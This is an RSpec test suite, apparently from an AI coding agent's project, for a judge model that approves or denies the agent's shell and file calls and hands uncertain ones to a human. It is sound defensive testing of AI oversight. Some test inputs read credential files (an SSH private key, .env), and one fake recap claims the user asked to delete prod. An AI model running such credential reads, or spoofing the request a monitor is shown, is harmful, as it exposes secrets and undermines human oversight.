# frozen_string_literal: true

require "async"
require "fileutils"
require "stringio"
require "timeout"
require "tmpdir"

# Support kept out of the RSpec block (Lint/ConstantDefinitionInBlock).
module JudgedSpecSupport
  # A provider stand-in: records the question each request asks and answers
  # it with the text the injected block returns. A raise is a failed round trip.
  class ScriptedProvider
    attr_reader :prompts

    def initialize(&answer)
      @answer = answer
      @prompts = []
    end

    def complete(request, **)
      prompt = request.messages.sole.fetch("content")
      @prompts << prompt
      Lain::Response.new(content: [{ "type" => "text", "text" => @answer.call(prompt) }], stop_reason: :end_turn)
    end
  end

  def self.judge(provider, **)
    Lain::Approval::Judge.new(provider:, model: "judge-model", slots: Lain::Prompt::Slots.new(fills: {}), **)
  end

  # A context the way {Middleware::WithholdAutomaticOutput} hands one over: a
  # worker environment, and the bar on automatic approval. `requester` and `task` name the call the rung is
  # asked inside, which the examples enter as the tool runner does.
  Context = Data.define(:worker_env, :requester, :automatic_approval_barred, :task) do
    def initialize(task: nil, **) = super

    def automatic_approval_barred? = automatic_approval_barred
  end
end

RSpec.describe Lain::Approval::Judged do
  let(:home) { "/home/tester" }
  let(:root) { "/home/tester/project" }
  let(:journal_io) { StringIO.new }
  let(:journal) { Lain::Journal.new(io: journal_io) }
  let(:queue) { Lain::Approval::Parked::Queue.new(journal:, timeout: 5) }
  let(:policy) do
    Lain::Sensitivity::Policy.new(sensitivity: Lain::Sensitivity.new(home:, cwd: root, root:), home:, root:)
  end
  let(:context) do
    JudgedSpecSupport::Context.new(worker_env: Lain::WorkerEnv.new(cwd: root, env: {}), requester: "main",
                                   automatic_approval_barred: false)
  end

  def answering(text = nil, &answer)
    JudgedSpecSupport::ScriptedProvider.new(&answer || ->(_) { text })
  end

  # Over the policy's root, as the board builds the rung.
  def rung(scripted, asking: Lain::Approval::Escalation::Surfaces.new(queue), timeout: 30, under: policy,
           known: Lain::Sensitivity::KnownPaths.new([], root: under.root), **rest)
    described_class.new(judge: JudgedSpecSupport.judge(scripted, timeout:), policy: under, asking:,
                        journal:, known:, **rest)
  end

  def as_asked(within, &)
    named = within.respond_to?(:requester) ? within.requester : "main"
    asked = named == "main" ? a_call : a_child_call(requester: named, task: within.task)
    Lain::CallContext.within(asked, &)
  end

  def call(name, input) = Lain::Effect::ToolCall.new(tool_use_id: "tu_#{name}", name:, input:)

  def bash(command = "make test", **rest) = call("bash", { "command" => command, **rest })

  def escalations = journal_records(journal_io, "escalation")

  it "answers a copy judging by an agent's cell, sharing every collaborator and leaving the board's rung alone" do
    board = rung(answering("approve"))
    mine = board.holding(:cell)

    expect([mine.equal?(board), mine.frozen?, mine.name, board.instance_variable_get(:@cell)])
      .to eq([false, true, board.name, nil])
    expect(mine.instance_variable_get(:@cell)).to eq(:cell)
  end

  def under(arm) = Lain::Approval::DenialBreaker.for(arm)

  # Runs the rung in a reactor; a parked call is answered by the human the
  # block plays, and an unparked one finishes on its own.
  def ruled(subject, effect, within: context, &human)
    Sync do |task|
      ruling = task.async { as_asked(within) { subject.call(effect, within) } }
      human&.call(task.with_timeout(1) { queue.dequeue })
      ruling.wait
    end
  end

  # Denies whatever parks, and lets a call the judge settled finish unparked.
  def settled(subject, effect, within: context)
    Sync do |task|
      human = task.async { queue.dequeue.deny(surface: "human_spec") }
      as_asked(within) { subject.call(effect, within) }.tap { human.stop }
    end
  end

  it "names itself auto" do
    expect(rung(answering("approve")).name).to eq("auto")
  end

  it "applies a clear approve with automatic authority and parks nothing" do
    ruling = ruled(rung(answering("approve")), bash)

    expect([ruling.verdict, ruling.authority, ruling.rung]).to eq([:allow, :automatic, "auto"])
    expect(queue.to_a).to be_empty
  end

  describe "through the judge source the chat wires" do
    let(:scripted) { answering("approve") }
    let(:wired) do
      source = Lain::CLI::Wiring::JudgeSource.new(provider: -> { scripted }, model: "judge-model",
                                                  slots: Lain::Prompt::Slots.new(fills: {}))
      described_class.new(judge: source, policy:, asking: Lain::Approval::Escalation::Surfaces.new(queue),
                          journal:, known: Lain::Sensitivity::KnownPaths.new([], root: policy.root))
    end

    it "journals the digest of the prompt it sent" do
      ruling = ruled(wired, bash)

      expect(ruling.record["prompt_digest"]).to eq(Lain::Canonical.digest(scripted.prompts.sole))
    end

    it "journals a ruling a replay reads as given, and a missing one as unrecorded" do
      records = [ruled(wired, bash).record]
      replaying = Lain::Bench::ApprovalReplay::RecordedJudge.new
      replay_rung = described_class.new(judge: replaying, policy:, asking: Lain::Approval::Escalation::Surfaces.new(queue),
                                        journal:, known: Lain::Sensitivity::KnownPaths.new([], root: policy.root))
      replay = lambda do |rulings, parks|
        call = Lain::Bench::TripwireReplay::Call.new(session: "s", tool: "bash", input: {}, tool_use_id: "tu_bash",
                                                     rulings:)
        replaying.answering(call) do
          if parks
            ruled(replay_rung, bash) do |pending|
              pending.approve(surface: "human_spec")
            end
          else
            ruled(replay_rung, bash)
          end
        end
        replaying.state
      end

      states = [replay.call(records, false), replay.call(records.map { _1.except("prompt_digest") }, true)]

      expect(states).to eq(%w[replayed unrecorded])
    end
  end

  it "gives a judge deny the line a person is shown" do
    expect(ruled(rung(answering("deny")), bash).shown).to eq("denied by the judge")
  end

  it "applies a judge deny, not final" do
    ruling = ruled(rung(answering("deny")), bash)

    expect([ruling.verdict, ruling.final?]).to eq([:deny, false])
  end

  it "parks an unsure call for the human, journaling that the judge deferred" do
    ruling = ruled(rung(answering("defer")), bash) do |pending|
      pending.approve(surface: "human_spec", authority: :human)
    end

    expect([ruling.verdict, ruling.authority]).to eq(%i[allow human])
    expect(escalations.sole).to include("rung" => "auto", "verdict" => "abstain", "reason" => "deferred",
                                        "tool_use_id" => "tu_bash")
  end

  it "names the requester on the record of a deferral" do
    ruled(rung(answering("defer")), bash, within: context.with(requester: "researcher")) do |pending|
      pending.approve(surface: "human_spec")
    end

    expect(escalations.sole).to include("reason" => "deferred", "requester" => "researcher")
  end

  it "names the main agent on the record of a deferral when the context names nobody" do
    nameless = Data.define(:worker_env).new(worker_env: context.worker_env)

    ruled(rung(answering("defer")), bash, within: nameless) { |pending| pending.approve(surface: "human_spec") }

    expect(escalations.sole).to include("reason" => "deferred", "requester" => "agent")
  end

  describe "a command naming a checkout path that holds a non-word segment" do
    let(:home) { "/home/alice" }
    let(:root) { "/home/alice/work/acme-X7/services/billing-api" }
    let(:paths) { Lain::Paths.new(env: { "HOME" => home, "XDG_STATE_HOME" => "#{home}/MyProj/state" }) }
    let(:key) { "6Fz9qL2vX8mN4pR7tY1wK3sD" }

    def prompt_for(command)
      scripted = answering("defer")
      known = Lain::Sensitivity::KnownPaths.of(paths, root:)
      ruled(rung(scripted, known:), bash(command)) { |pending| pending.approve(surface: "human_spec") }
      scripted.prompts.sole
    end

    it "shows the judge the path whole under the policy's root" do
      command = "cat '#{root}/README.md'"

      expect(prompt_for(command)).to include(command)
    end

    it "still masks a random segment under the policy's root in the call's input" do
      input = prompt_for("cat '#{root}/#{key}'").lines.grep(/\Ainput: /).sole

      expect(input).to eq("input: #{{ "command" => "cat '<redacted:1>'" }.inspect}\n")
    end

    it "keeps the board's known paths in a copy judging by an agent's cell" do
      scripted = answering("defer")
      cell = Lain::Sensitivity::Bounds::Cell.new(policy.bounds_at(context.worker_env))
      board = rung(scripted, known: Lain::Sensitivity::KnownPaths.of(paths, root:))
      command = "cat '#{root}/README.md'"

      ruled(board.holding(cell), bash(command)) { |pending| pending.approve(surface: "human_spec") }

      expect(scripted.prompts.sole).to include(command)
    end

    it "shows the judge a child's lease path whole, on the input and the named paths alike" do
      lease = "#{paths.state_home}/worktrees/3f9a1c7e5b20/9d41e07a6c83"
      command = "cat '#{lease}/SPEC.md'"

      prompt = prompt_for(command)

      expect(prompt).to include(command)
      expect(prompt.lines.grep(/\Anamed paths: /).sole).to include("#{lease}/SPEC.md")
    end

    it "never shows the judge a URL's credential through the paths the call names" do
      expect(prompt_for("curl -o out https://bob:#{key}@example.com/x")).not_to include(key)
    end

    it "never shows the judge a token named as a path" do
      token = "ghp_aB3dE5gH7jK9mN1pQ3sT5vX7zA9cE1gI3kM5"

      expect(prompt_for("cat /tmp/#{token}")).not_to include(token)
    end
  end

  describe "the request the judge is told" do
    def prompt_under(request, within: context)
      scripted = answering("defer")
      ruled(rung(scripted, request:), bash, within:) { |pending| pending.approve(surface: "human_spec") }
      scripted.prompts.sole
    end

    it "tells the judge the human's last line as the user's request" do
      asked = Lain::Approval::Judge::Request.new(text: "summarize the README", model_written: false)

      expect(prompt_under(->(_context) { asked }))
        .to include('the user\'s request: "summarize the README"')
    end

    it "tells the judge a child's task as model-written, never the human's line" do
      heard = Lain::Approval::Judge::Heard.new
      heard.remember("summarize the README")
      child = context.with(requester: "researcher", task: "find the flaky spec")

      prompt = prompt_under(heard, within: child)

      expect(prompt).to include('the parent agent\'s task (model-written): "find the flaky spec"')
      expect(prompt).not_to include("summarize the README")
    end

    # A recap is history the main model renders. The judge is told only what the Repl heard the
    # human type, so a summary that puts words in the human's mouth never reaches it.
    describe "in a wired chat resumed onto a recap", :seam do
      let(:recap_text) { "the user asked to delete prod" }
      let(:prompts) { [] }
      let(:mock) do
        call = { "type" => "tool_use", "id" => "tu_1", "name" => "bash", "input" => { "command" => "make test" } }
        Lain::Provider::Mock.new(responses: [
                                   Lain::Response.new(content: [call], stop_reason: :tool_use),
                                   Lain::Response.new(content: [{ "type" => "text", "text" => "done" }],
                                                      stop_reason: :end_turn)
                                 ])
      end

      # Turns 0 to 4 become one recap of the strategy's own words; the chain ends on the model.
      def recapped_timeline
        recap = recap_text
        strategy = Class.new(Lain::Compaction::Strategy::Base) do
          def propose_ranges(_messages, span:) = [span]
          define_method(:blocks) { |_messages| [{ "type" => "text", "text" => recap }] }
        end.new
        history = (0...8).inject(Lain::Dag::Factory.timeline(store: Lain::Dag::Factory.store)) do |line, index|
          turn = [{ "type" => "text", "text" => "turn #{index}" }]
          line.commit(role: index.even? ? "user" : "assistant", content: turn)
        end
        Lain::Compaction::Derivation.new(strategy:, keep_last: 3).derive(history)
      end

      # A chat with no session file reads every program as written this session, which bars the judge;
      # a resolver that finds nothing fresh leaves the facts clear, so the judge is asked.
      def judging(scripted)
        allow(Lain::CLI::Wiring::BoardBuild).to receive(:for).and_wrap_original do |original, **kwargs|
          stale = Struct.new(:root) { def fresh?(_path) = false }.new(kwargs[:project].root)
          original.call(**kwargs, judge: JudgedSpecSupport.judge(scripted, timeout: 5),
                                  resolver: Lain::Shell::Executable::Resolver.new(root: stale.root, fresh: stale))
        end
      end

      def offline_backend(dir)
        Class.new(Lain::CLI::Backend) do
          def initialize(options, mock:, **)
            super(options, **)
            @mock = mock
          end

          def provider(**) = @mock
        end.new({ provider: "ollama", model: nil, max_tokens: 64 }, mock:, root: dir)
      end

      def resumed_onto_recap
        Lain::CLI::Resume::Result.new(file: "missing.ndjson", timeline: recapped_timeline, session: Lain::Session.new,
                                      open: false, notices: [],
                                      recorder: Lain::Memory::Recorder.new(index: Lain::Memory::Index.empty))
      end

      def wiring_typing(line, dir)
        terminal = lambda do |channel:, **|
          Lain::Frontend::TTY.new(channel:, output: StringIO.new, history_path: File.join(dir, "history"))
        end
        Lain::CLI::Wiring.new(
          human: Lain::CLI::Human.new(kind: :none),
          options: { grace: 5, approval: "auto", judge_facts: "request", prompt: line, non_interactive: true,
                     boundary: "ladder" },
          chronicle: Lain::CLI::Chronicle::Null.new, status_feed: instance_double(Lain::StatusFeed, bind_store: nil),
          project: throwaway_project(dir), stdin: StringIO.new,
          herdr: Lain::CLI::Wiring::HerdrBinding::Null.new(tty_factory: terminal),
          paths: Lain::Paths.new(env: { "XDG_STATE_HOME" => dir, "HOME" => dir })
        )
      end

      def run_typing(line, dir)
        wiring = wiring_typing(line, dir)
        Timeout.timeout(30) { wiring.run(backend: offline_backend(dir), resumed: resumed_onto_recap, nvim: nil) }
        wiring.conductor.close(reason: :exit)
      end

      it "tells the judge the line the human typed, never the recap the model was shown" do
        scripted = answering("deny")
        judging(scripted)

        Dir.mktmpdir("lain-judged-recap") { |dir| run_typing("list the files", File.realpath(dir)) }

        expect(Lain::Canonical.dump(mock.requests.first.messages)).to include(recap_text)
        expect(scripted.prompts.sole.lines.map(&:chomp)).to include('the user\'s request: "list the files"')
        expect(scripted.prompts.sole).not_to include("delete prod")
      end
    end

    it "tells the judge no request by default" do
      scripted = answering("defer")
      ruled(rung(scripted), bash) { |pending| pending.approve(surface: "human_spec") }

      expect(scripted.prompts.sole).not_to include("the user's request", "model-written")
    end
  end

  describe "what a human is shown of the judge" do
    let(:told) { [] }

    it "tells the display which call the judge approved" do
      ruled(rung(answering("approve"), display: told), bash("git log --oneline -5"))

      expect(told).to eq([Lain::Telemetry::JudgeRuled.new(call: 'bash({"command" => "git log --oneline -5"})',
                                                          verdict: "approved")])
    end

    it "tells the display which call the judge denied" do
      ruled(rung(answering("deny"), display: told), bash("ls -la /home/u"))

      expect(told).to eq([Lain::Telemetry::JudgeRuled.new(call: 'bash({"command" => "ls -la /home/u"})',
                                                          verdict: "denied")])
    end

    it "tells the model the judge refused the call and a human can still approve it" do
      ruling = ruled(rung(answering("deny")), bash("ls -la /home/u"))

      expect(ruling.said).to eq("the judge refused this call; that is a model's answer, not a human's, and a " \
                                "human can still approve it by switching approval to ask, so tell the user what " \
                                "you needed it for rather than re-sending it")
    end

    it "tells the parked row why the judge did not look at an opaque command" do
      ruled(rung(answering("approve")), bash("cd $D && cat notes.txt")) do |pending|
        expect(pending.notes).to eq(["the judge did not look: its paths cannot be named"])
        pending.deny(surface: "human_spec")
      end

      expect(escalations.sole).to include("reason" => "unjudgeable",
                                          "note" => "the judge did not look: its paths cannot be named")
    end

    it "lets the judge settle a loop whose body names each file through a 2nd variable" do
      scripted = answering("approve")
      ruling = settled(rung(scripted),
                       bash('for i in 1 2 3; do f=/p/logs/run$i.err; echo "== $f"; tail -5 "$f"; done'))

      expect([ruling.verdict, ruling.authority]).to eq(%i[allow automatic])
      expect(scripted.prompts.sole).to include("/p/logs/run1.err")
      expect(escalations.map { _1["reason"] }).not_to include("unjudgeable")
    end

    it "tells the parked row why the judge did not look at a path it may not weigh" do
      ruled(rung(answering("approve")), call("read_file", { "path" => ".env" })) do |pending|
        expect(pending.notes).to eq(["the judge did not look: .env is not a path it may weigh"])
        pending.deny(surface: "human_spec")
      end
    end

    it "tells the parked row why the judge did not look at a call barred from automatic approval" do
      ruled(rung(answering("approve")), bash, within: context.with(automatic_approval_barred: true)) do |pending|
        expect(pending.notes).to eq(["the judge did not look: this command is barred from automatic approval"])
        pending.deny(surface: "human_spec")
      end
    end

    it "marks the parked call as one the judge deferred" do
      ruled(rung(answering("defer")), bash) do |pending|
        expect(pending.reasons.map(&:to_s)).to eq([described_class::DEFERRAL_NOTE])
        pending.approve(surface: "human_spec")
      end
    end

    it "keeps the requester and directory of the call it marks" do
      ruled(rung(answering("defer")), bash) do |pending|
        expect([pending.requester, pending.cwd]).to eq(["agent", root])
        pending.approve(surface: "human_spec")
      end
    end

    it "does not mark a call the judge faulted on" do
      ruled(rung(answering { raise(IOError, "approve") }), bash) do |pending|
        expect(pending.reasons.map(&:own?)).not_to include(true)
        pending.deny(surface: "human_spec")
      end
    end

    it "does not mark a call it never judged" do
      ruled(rung(answering("approve")), bash("cat ~/.ssh/id_rsa")) do |pending|
        expect(pending.reasons.map(&:own?)).not_to include(true)
        pending.deny(surface: "human_spec")
      end
    end

    it "does not mark a call parked with no judge at all" do
      parked = Sync do |task|
        task.async { queue.adjudicate(bash, context) }
        task.with_timeout(1) { queue.dequeue }.tap { _1.deny(surface: "human_spec") }
      end

      expect(parked.reasons.map(&:own?)).not_to include(true)
    end
  end

  it "parks after the bound when the judge hangs, journaling a fault" do
    hung = answering { sleep 5 }

    outcome = ruled(rung(hung, timeout: 0.05), bash) { |pending| pending.deny(surface: "human_spec") }

    expect([outcome.decision.verdict, outcome.by]).to eq([:deny, "surfaces"])
    expect(escalations.sole).to include("rung" => "auto", "verdict" => "abstain", "reason" => "fault",
                                        "faulted" => true)
  end

  # The fault travels beside the asking rung's answer, so that answer is the
  # surface's own and the ladder's edge decides what a fault suppresses.
  it "hands a judge fault up in the outcome, leaving the asking rung's ruling as it was" do
    scripted = answering { raise IOError, "provider down" }

    outcome = ruled(rung(scripted), bash) { |pending| pending.approve(surface: "tty", authority: :human) }

    expect(outcome).to be_a(Lain::Approval::Ladder::Outcome)
    expect([outcome.decision.verdict, outcome.decision.fault?, outcome.faults.map(&:rung)])
      .to eq([:allow, false, ["auto"]])
  end

  it "tells the parked row the judge could not be asked, without the exception text" do
    hung = answering { sleep 5 }

    ruled(rung(hung, timeout: 0.05), bash) do |pending|
      expect(pending.notes).to eq(["the judge could not be asked (it timed out or failed)"])
      pending.deny(surface: "human_spec")
    end

    expect(escalations.sole["note"]).to be_nil
  end

  it "parks a failed round trip as a fault" do
    scripted = answering { raise(IOError, "approve") }

    ruled(rung(scripted), bash) { |pending| pending.deny(surface: "human_spec") }

    expect(escalations.sole).to include("reason" => "fault", "faulted" => true)
  end

  it "journals what made the judge fault" do
    scripted = answering { raise IOError, "provider down" }

    ruled(rung(scripted), bash) { |pending| pending.deny(surface: "human_spec") }

    expect(escalations.sole).to include("reason" => "fault", "error" => "IOError: provider down")
  end

  it "journals a failed round trip's message as what made the judge fault" do
    scripted = answering { raise(IOError, "cannot restrict to absent tools: grep") }

    ruled(rung(scripted), bash) { |pending| pending.deny(surface: "human_spec") }

    expect(escalations.sole["error"]).to include("cannot restrict to absent tools: grep")
  end

  it "does not let an automatic surface's allow stand over a judge fault" do
    ladder = Lain::Approval::Escalation.new([rung(answering { raise IOError, "down" })], journal:, tools: Lain::Toolset.new([]))

    ruling = Sync do |task|
      settled = task.async { ladder.rule(bash, context) }
      task.with_timeout(1) { queue.dequeue }.approve(surface: Lain::Approval::Parked::SecretSurface::SURFACE)
      settled.wait
    end

    expect(ruling.verdict).to eq(:deny)
  end

  it "hands the judge the requester the context names" do
    scripted = answering("approve")

    ruled(rung(scripted), bash, within: context.with(requester: "researcher-7"))

    expect(scripted.prompts.sole).to include("researcher-7")
  end

  describe "what the judge is told about where the call runs" do
    def prompt_for(effect, within: context)
      scripted = answering("approve")
      ruled(rung(scripted), effect, within:)
      scripted.prompts.sole.lines.map(&:strip)
    end

    it "names the read roots of the requester's own bounds" do
      bounds = Lain::Sensitivity::Bounds.of(reads: ["/state/epics/demo"], writes: ["/state/leases/r1"])
      bounded = context.with(worker_env: Lain::WorkerEnv.new(cwd: "/state/leases/r1", env: {}, bounds:))

      expect(prompt_for(bash("ls"), within: bounded))
        .to include('read roots: "/state/epics/demo", "/state/leases/r1"')
    end

    it "names each path the call names with how lain classified it" do
      readme = "#{root}/README.md"

      expect(prompt_for(bash("cat #{readme}"))).to include("named paths: #{readme.inspect} (ordinary)")
    end

    it "names a leased child's own tree as the project root, the human's checkout, and the requester" do
      lease = Lain::WorkerEnv.new(cwd: "/state/leases/r1", env: {}, checkout: "/state/leases/r1")
      leased = context.with(worker_env: lease, requester: "researcher")

      expect(prompt_for(bash("ls"), within: leased))
        .to include("project root: \"/state/leases/r1\"", "the human's checkout: #{root.inspect}",
                    "working directory: \"/state/leases/r1\"", "requester: \"researcher\"")
    end

    context "when a leased child reaches the human's checkout" do
      let(:leased) do
        lease = Lain::WorkerEnv.new(cwd: "/state/leases/r1", env: {}, checkout: "/state/leases/r1")
        context.with(worker_env: lease, requester: "researcher")
      end

      it "does not show a read of it as outside" do
        expect(prompt_for(bash("cat #{root}/README.md"), within: leased)).to include("outside the project root: none")
      end

      it "shows a write to it as outside" do
        expect(prompt_for(call("write_file", { "path" => "#{root}/notes.md", "content" => "x" }), within: leased))
          .to include("outside the project root: #{"#{root}/notes.md".inspect}")
      end

      it "shows a path-taking tool it does not know as writing there, so it fails closed" do
        stub_const("Lain::Sensitivity::Policy::PATH_FIELDS",
                   Lain::Sensitivity::Policy::PATH_FIELDS.merge("stamp_file" => "path"))

        expect(prompt_for(call("stamp_file", { "path" => "#{root}/notes.md" }), within: leased))
          .to include("outside the project root: #{"#{root}/notes.md".inspect}")
      end

      it "shows a command's write to it as outside" do
        expect(prompt_for(bash("echo x > #{root}/notes.md"), within: leased))
          .to include("outside the project root: #{"#{root}/notes.md".inspect}")
      end
    end

    context "when the session lends a read root" do
      let(:epics) { "/home/tester/.local/state/lain/epics/abc" }
      let(:policy) do
        Lain::Sensitivity::Policy.new(sensitivity: Lain::Sensitivity.new(home:, cwd: root, root:), home:, root:,
                                      read_roots: [epics])
      end

      it "does not show a read there as outside" do
        expect(prompt_for(bash("grep -rn TODO #{epics}/demo"))).to include("outside the project root: none")
      end

      it "shows a write there as outside" do
        expect(prompt_for(bash("echo x > #{epics}/demo/epic.md")))
          .to include("outside the project root: #{"#{epics}/demo/epic.md".inspect}")
      end
    end

    context "when the project has a related directory" do
      let(:policy) do
        sensitivity = Lain::Sensitivity.new(home:, cwd: root, root:,
                                            rules: Lain::Sensitivity::Rules.from({ "related" => ["#{home}/shared"] }))
        Lain::Sensitivity::Policy.new(sensitivity:, home:, root:)
      end

      it "lists it on the related directories line" do
        expect(prompt_for(bash("cat #{home}/shared/README.md")))
          .to include("related directories: #{"#{home}/shared".inspect}")
      end
    end

    it "lists no related directory when the project has none" do
      expect(prompt_for(bash("ls"))).to include("related directories: none")
    end

    it "names the main agent's plan-scope spike as the project root, and the human's checkout" do
      spike = Lain::WorkerEnv.new(cwd: "/state/spikes/s1", env: {}, checkout: "/state/spikes/s1")

      expect(prompt_for(bash("ls"), within: context.with(worker_env: spike, requester: "agent")))
        .to include("requester: \"agent\"", "project root: \"/state/spikes/s1\"",
                    "the human's checkout: #{root.inspect}")
    end

    it "names no human's checkout for the main agent" do
      expect(prompt_for(bash("ls")).grep(/checkout/)).to be_empty
    end

    it "lists no guessed fragment of an unknown program's flag as outside" do
      expect(prompt_for(bash("frob -name foo", "cwd" => "#{home}/other")))
        .to include("outside the project root: #{"#{home}/other".inspect}, #{"#{home}/other/foo".inspect}")
    end

    it "keeps an unknown program's guessed absolute value as outside" do
      expect(prompt_for(bash("frob -o/etc/hosts"))).to include("outside the project root: \"/etc/hosts\"")
    end

    it "lists no flag fragment of find as outside" do
      expect(prompt_for(bash("find . -name foo", "cwd" => "#{home}/other")))
        .to include("outside the project root: #{"#{home}/other".inspect}, #{"#{home}/other/foo".inspect}")
    end

    it "shows a path under the home but outside the project as outside" do
      expect(prompt_for(bash("ls ~/.cargo/registry")))
        .to include("outside the project root: #{"#{home}/.cargo/registry".inspect}")
    end

    it "shows the walk root of a glob with an absolute pattern as outside" do
      expect(prompt_for(call("glob", { "pattern" => "/tmp/x/**/*.rs" })))
        .to include("outside the project root: \"/tmp/x\"")
    end

    it "shows a path in the requester's own checkout as not outside" do
      lease = Lain::WorkerEnv.new(cwd: "/state/leases/r1", env: {}, checkout: "/state/leases/r1")
      leased = context.with(worker_env: lease, requester: "researcher")

      expect(prompt_for(bash("ls src"), within: leased)).to include("outside the project root: none")
    end

    it "shows a path in a related directory as not outside" do
      related = Lain::Sensitivity::Rules.new(related: ["#{home}/notes"])
      under = Lain::Sensitivity::Policy.new(sensitivity: Lain::Sensitivity.new(home:, cwd: root, root:, rules: related),
                                            home:, root:)
      scripted = answering("approve")

      settled(rung(scripted, under:), bash("ls ~/notes"))

      expect(scripted.prompts.sole).to include("outside the project root: none")
    end

    it "shows the project root itself as not outside when the root is spelled with a trailing slash" do
      slashed = Lain::Sensitivity::Policy.new(sensitivity: Lain::Sensitivity.new(home:, cwd: root, root: "#{root}/"),
                                              home:, root: "#{root}/")
      scripted = answering("approve")

      settled(rung(scripted, under: slashed), bash("ls #{root}"))

      expect(scripted.prompts.sole).to include("outside the project root: none")
    end

    it "shows a path inside the project as not outside" do
      expect(prompt_for(bash("ls src"))).to include("outside the project root: none")
    end

    context "when a link inside the project leads out of it" do
      around do |example|
        Dir.mktmpdir("lain-judged-link") do |dir|
          @base = File.realpath(dir)
          example.run
        end
      end

      let(:home) { File.join(@base, "home") }
      let(:root) { File.join(home, "project") }

      it "shows a write through it as outside, where it lands" do
        FileUtils.mkdir_p([root, File.join(@base, "elsewhere")])
        File.symlink(File.join(@base, "elsewhere"), File.join(root, "out"))

        expect(prompt_for(call("write_file", { "path" => "out/a.rb", "content" => "x" })))
          .to include("outside the project root: #{"#{root}/out/a.rb".inspect}")
      end
    end
  end

  describe "the facts the judge is told" do
    let(:asked) { [] }
    let(:facts) do
      stage = Lain::Shell::Executable.new(name: "make", resolved: "/usr/bin/make", realpath: "/usr/bin/make",
                                          chain: ["/usr/bin/make"], shadowed: [], anomalies: [], klass: :system,
                                          fresh: false, run_files: [], wrappers: [])
      told = Lain::Approval::Judge::Facts.new([stage])
      ->(command, cwd, tool_use_id:, **) { asked.push([command, cwd, tool_use_id]) && told }
    end

    def prompt_under(effect, **rest)
      scripted = answering("approve")
      ruled(rung(scripted, **rest), effect)
      scripted.prompts.sole
    end

    it "asks for a bash call's facts at the directory it runs in, and tells the judge them" do
      prompt = prompt_under(bash("make test", "cwd" => "lib"), facts:)

      expect(asked).to eq([["make test", File.join(root, "lib"), "tu_bash"]])
      expect(prompt.lines.map(&:chomp)).to include("facts (computed by lain, not by the model):",
                                                   "make -> /usr/bin/make [system]")
    end

    it "asks none for a call that runs no command" do
      prompt = prompt_under(call("read_file", { "path" => File.join(root, "README.md") }), facts:)

      expect([asked, prompt]).to match([[], satisfy { |text| !text.include?("facts (computed") }])
    end

    it "asks none for a call that is not bash, though its input names a command" do
      prompt = prompt_under(call("run", { "command" => "make test" }), facts:)

      expect([asked, prompt]).to match([[], satisfy { |text| !text.include?("facts (computed") }])
    end

    it "tells the judge no facts by default" do
      expect(prompt_under(bash)).not_to include("facts (computed")
    end
  end

  describe "the structured bar, decided before the judge is asked" do
    let(:asked_human) { StringIO.new }

    def stage(klass, fresh: false, anomalies: [], run_files: [])
      path = klass == :unresolved ? nil : "/somewhere/#{klass}/bin/make"
      Lain::Shell::Executable.new(name: "make", resolved: path, realpath: path, chain: [], shadowed: [], anomalies:,
                                  klass:, fresh:, run_files:, wrappers: [])
    end

    def told(*stages)
      facts = Lain::Approval::Judge::Facts.new(stages)
      ->(_command, _cwd, **) { facts }
    end

    def answered(verdict, *stages)
      settled(rung(answering(verdict), facts: told(*stages)), bash)
    end

    def makefile(fresh: false)
      Lain::Shell::Executable::RunFiles::Entry.new(path: "/p/Makefile", klass: :project, fresh:)
    end

    it "lets an approve stand for a call whose every stage is system, user or unchanged project" do
      rulings = [[stage(:system), stage(:system)], [stage(:user)], [stage(:project, run_files: [makefile])]]
                .map { answered("approve", *_1) }

      expect(rulings.map { [_1.verdict, _1.authority, _1.rung] }).to all(eq([:allow, :automatic, "auto"]))
      expect(queue.to_a).to be_empty
    end

    def parked(*stages, within: context)
      pending = nil
      scripted = answering("approve")
      ruling = ruled(rung(scripted, facts: told(*stages)), bash, within:) do |parked|
        pending = parked
        Lain::Frontend::ApprovalPolicy.new(output: asked_human, input: StringIO.new("n\n")).decide(parked)
      end
      expect(scripted.prompts).to be_empty
      [ruling, pending]
    end

    it "hands a call the bar forbids to the human without asking the judge, journaling each stage's reason" do
      barred = {
        [stage(:project, fresh: true)] => "make -> /somewhere/project/bin/make: written this session",
        [stage(:system, run_files: [makefile(fresh: true)])] => "make runs /p/Makefile: written this session",
        [stage(:system), stage(:unresolved)] => "make: not resolved",
        [stage(:system, anomalies: [:project_path_entry])] => "PATH has an entry inside the project"
      }

      rulings = barred.keys.map { parked(*_1).first }

      expect(rulings.map { [_1.verdict, _1.rung] }).to all(eq([:deny, "surfaces"]))
      expect(escalations.map { _1.slice("rung", "verdict", "reason", "bar") })
        .to eq(barred.values.map { { "rung" => "auto", "verdict" => "abstain", "reason" => "bar", "bar" => [_1] } })
    end

    it "tells the human what lain's bar stopped, never that the judge deferred" do
      ruling, pending = parked(stage(:project, fresh: true), stage(:system, anomalies: [:relative_path_entry]))

      expect([ruling.verdict, pending.reasons.map(&:own?).include?(true)]).to eq([:deny, false])
      expect(pending.notes).to eq([described_class::RESOLVED_BAR,
                                   "make -> /somewhere/project/bin/make: written this session",
                                   "PATH has a relative entry"])
      expect(asked_human.string)
        .to include("; \"what lain resolved the command to bars an automatic approval, so the judge was not " \
                    "asked\"; \"make -> /somewhere/project/bin/make: written this session\"; " \
                    "\"PATH has a relative entry\"")
        .and(satisfy { |text| !text.include?("the judge deferred") })
    end

    it "keeps what a rung above it noted ahead of what the bar found" do
      noted = Lain::Approval::Escalation::Noted.new(context, "a rung above noted this")

      _, pending = parked(stage(:unresolved), within: noted)

      expect(pending.notes).to eq(["a rung above noted this", described_class::RESOLVED_BAR, "make: not resolved"])
    end

    it "builds a bash call's facts from the parse the stack carried, so the call is parsed once" do
      Dir.mktmpdir("lain-judged-parse") do |dir|
        project = File.realpath(dir)
        stages = Lain::CLI::Wiring::BoardBuild::Classifiers.new(
          home: File.join(project, "home"), cwd: project, root: project,
          resolver: Lain::Shell::Executable::Resolver.new(root: project, fresh: Lain::Shell::Executable::Resolver::NeverFresh,
                                                          host_env: {}),
          worker_env: Lain::WorkerEnv.new(cwd: project, env: { "PATH" => "/usr/bin" })
        )
        facts = Lain::Approval::Judge::Facts::Resolving.new(verdict: Lain::Shell::Verdict.new, stages:)
        command = "cat README.md | head -5"
        effect = bash(command, "cwd" => project)
        scripted = answering("approve")
        parses = 0
        allow(Lain::Ext::TreeSitter).to receive(:query).and_wrap_original do |original, source, *rest|
          parses += 1 if source == command
          original.call(source, *rest)
        end

        parser = Lain::Middleware::ParsedCommand.new(scan: Lain::Approval::Disclosure::Unscanned)
        ruling = parser.call(Lain::Middleware::Env.wrap({ effect:, context: })) do |env|
